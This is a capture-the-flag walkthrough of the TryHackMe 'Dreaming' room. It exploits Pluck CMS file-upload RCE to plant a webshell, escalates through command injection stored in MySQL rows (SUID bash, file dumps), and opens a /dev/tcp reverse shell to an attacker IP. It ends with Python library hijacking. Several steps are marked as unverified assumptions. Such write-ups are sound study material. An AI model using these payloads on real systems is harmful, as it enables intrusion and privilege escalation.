# TryHackMe: Dreaming — Easy

**Category:** CTF / Boot-to-Root (Web, Privilege Escalation)
**Room Link:** https://tryhackme.com/room/dreaming

## TL;DR

An exposed Pluck CMS 4.7.13 instance is compromised via authenticated file upload RCE (CVE-2020-29607) using the default password to gain a webshell, which leaks SSH credentials for `lucien` inside `/opt/test.py`. From there, MySQL command injection through a `sudo`-run Python script (`getDreams.py`) yields access as `death`, and writable Python standard library hijacking (`shutil.py`) allows reading `morpheus`'s flag.

## Recon

Host reachability check (TTL 62 indicates a Linux target):

```bash
ping <TARGET_IP>
```

Service and version scan:

```bash
nmap -sC -sV <TARGET_IP>
```

Open ports discovered:
- `22/tcp` — OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
- `80/tcp` — Apache httpd 2.4.41 ((Ubuntu)), serving the default Apache2 Ubuntu page

![nmap scan showing open ports 22 and 80](../assets/dreaming/dreaming-01-nmap-scan.png)

## Enumeration

Directory brute-forcing against the web server:

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/common.txt -k
```

Findings:
- `/app` returned a `301` redirect to `/app/`.
- Browsing `http://<TARGET_IP>/app/` exposed directory listing containing `pluck-4.7.13/`.
- Opening `http://<TARGET_IP>/app/pluck-4.7.13/?file=dreaming` revealed a Pluck CMS 4.7.13 site titled `dreaming` with an admin login at `/app/pluck-4.7.13/login.php`.

![gobuster output discovering the /app directory](../assets/dreaming/dreaming-02-gobuster-dir.png)

Searching for known vulnerabilities in Pluck CMS 4.7.13 identified **CVE-2020-29607** (Exploit-DB 49909): Authenticated File Upload Remote Code Execution.

![browser showing Pluck CMS 4.7.13 login page](../assets/dreaming/dreaming-03-pluck-login.png)

## Exploitation

1. Confirm the Pluck CMS admin login accepts the default password `password` (assumed step — verify).

2. Run the Exploit-DB 49909 script against the target to upload the `p0wny@shell` PHP webshell (`shell.phar`):

```bash
python3 49909.py <TARGET_IP> 80 password /app/pluck-4.7.13
```

The webshell is uploaded to `http://<TARGET_IP>:80/app/pluck-4.7.13/files/shell.phar`.

![exploit execution and uploaded p0wny@shell webshell](../assets/dreaming/dreaming-04-pluck-webshell.png)

3. From the webshell, inspect the root directory and `/opt`:

```bash
cd /
```

```bash
ls
```

```bash
cd /opt
```

```bash
ls
```

This reveals `/kingdom_backup` at the root and two scripts in `/opt`: `getDreams.py` and `test.py`.

4. Read `/opt/test.py`:

```bash
cat /opt/test.py
```

The script tests a login against `http://127.0.0.1/app/pluck-4.7.13/login.php` and contains the comment `#Todo add myself as a user` along with the hardcoded password `HeyLucien#@1999!`.

![/opt/test.py revealing Lucien's hardcoded password](../assets/dreaming/dreaming-05-test-py-creds.png)

5. Authenticate via SSH as `lucien` using the recovered password:

```bash
ssh lucien@<TARGET_IP>
```

6. Read Lucien's flag:

```bash
ls
```

```bash
cat lucien_flag.txt
```

Flag obtained.

![SSH session as lucien displaying lucien_flag.txt](../assets/dreaming/dreaming-06-lucien-ssh-flag.png)

## Privilege Escalation

### `lucien` → `death` (MySQL-backed Command Injection)

1. Review `lucien`'s command history:

```bash
history
```

This exposes MySQL credentials (`lucien` / `lucien42DBPASSWORD`) and a previous edit to `/usr/lib/python3.8/shutil.py`.

![lucien bash history showing MySQL credentials and shutil.py edit](../assets/dreaming/dreaming-07-lucien-history.png)

2. Log in to MySQL using the recovered credentials:

```bash
mysql -u lucien -plucien42DBPASSWORD
```

3. Enumerate databases, the `library.dreams` table, and user privileges:

```bash
SHOW DATABASES;
```

```bash
USE library;
```

```bash
SHOW TABLES;
```

```bash
SELECT * FROM dreams;
```

```bash
DESCRIBE dreams;
```

```bash
SHOW GRANTS FOR CURRENT_USER();
```

`dreams` contains `dreamer` (`varchar(50)`) and `dream` (`varchar(255)`), and `lucien@localhost` holds `SELECT`, `INSERT`, and `UPDATE` privileges.

![MySQL dreams table contents and schema](../assets/dreaming/dreaming-08-mysql-dreams-table.png)

4. Verify `sudo` permissions allowing `lucien` to execute `/home/death/getDreams.py` as `death` (assumed step — verify):

```bash
sudo -l
```

5. Because `getDreams.py` passes database values unsafely into a shell `echo` command, inject a command into the `dreamer` column using `;` to break out and `#` to comment out the trailing text:

```bash
INSERT INTO dreams (dreamer, dream) VALUES ('test; cat /home/death/* #', 'x');
```

An alternative payload sets the SUID bit on `/bin/bash`:

```bash
INSERT INTO dreams (dreamer, dream) VALUES ('test; chmod u+s /bin/bash #', 'x');
```

6. Trigger `getDreams.py` as `death`:

```bash
sudo -u death /usr/bin/python3 /home/death/getDreams.py
```

The injected command dumps `/home/death/*`, returning Death's flag (**Flag obtained**) and the MySQL credentials for `death` (`death` / `!mementoMORI666!`).

![getDreams.py execution outputting death's flag and DB credentials](../assets/dreaming/dreaming-09-death-flag-injection.png)

7. Clean up the earlier injection rows and insert a reverse shell payload into the wider `dream` column (`varchar(255)`):

```bash
UPDATE dreams SET dreamer='test', dream='x' WHERE dreamer='test; cat /home/death/* #';
```

```bash
UPDATE dreams SET dreamer='test', dream='x' WHERE dreamer='test; chmod u+s /bin/bash #';
```

```bash
INSERT INTO dreams (dreamer, dream) VALUES ('test', '; bash -c "bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1" #');
```

8. Start a Netcat listener on the attacker machine:

```bash
nc -lvnp 4444
```

9. Re-run `getDreams.py` as `death` to trigger the reverse shell:

```bash
sudo -u death /usr/bin/python3 /home/death/getDreams.py
```

10. Confirm the shell runs as `death`:

```bash
whoami
```

![netcat listener receiving reverse shell as death](../assets/dreaming/dreaming-10-death-reverse-shell.png)

### `death` → `morpheus` (Python Library Hijacking)

11. Inspect `/home/morpheus`:

```bash
cd /home/morpheus && ls -la
```

`morpheus_flag.txt` is initially unreadable by `death` (`-rw-rw----`), alongside `kingdom` and `restore.py`.

12. Leverage the writable `/usr/lib/python3.8/shutil.py` spotted earlier in `lucien`'s bash history to inject a payload (such as changing permissions on `morpheus_flag.txt`) so it executes when `restore.py` runs as `morpheus` via a scheduled job (assumed step — verify).

13. Confirm permissions on `morpheus_flag.txt` changed and read the flag:

```bash
ls -la /home/morpheus/morpheus_flag.txt
```

```bash
cat /home/morpheus/morpheus_flag.txt
```

Flag obtained.

![morpheus_flag.txt permissions changed and flag read](../assets/dreaming/dreaming-11-morpheus-flag.png)

## Key Takeaway

Default CMS credentials, hardcoded passwords in scripts, and command histories frequently turn a single web foothold into full lateral movement. Passing untrusted database values to a shell command creates second-order command injection, and leaving standard Python library modules writable enables trivial privilege escalation through library hijacking.
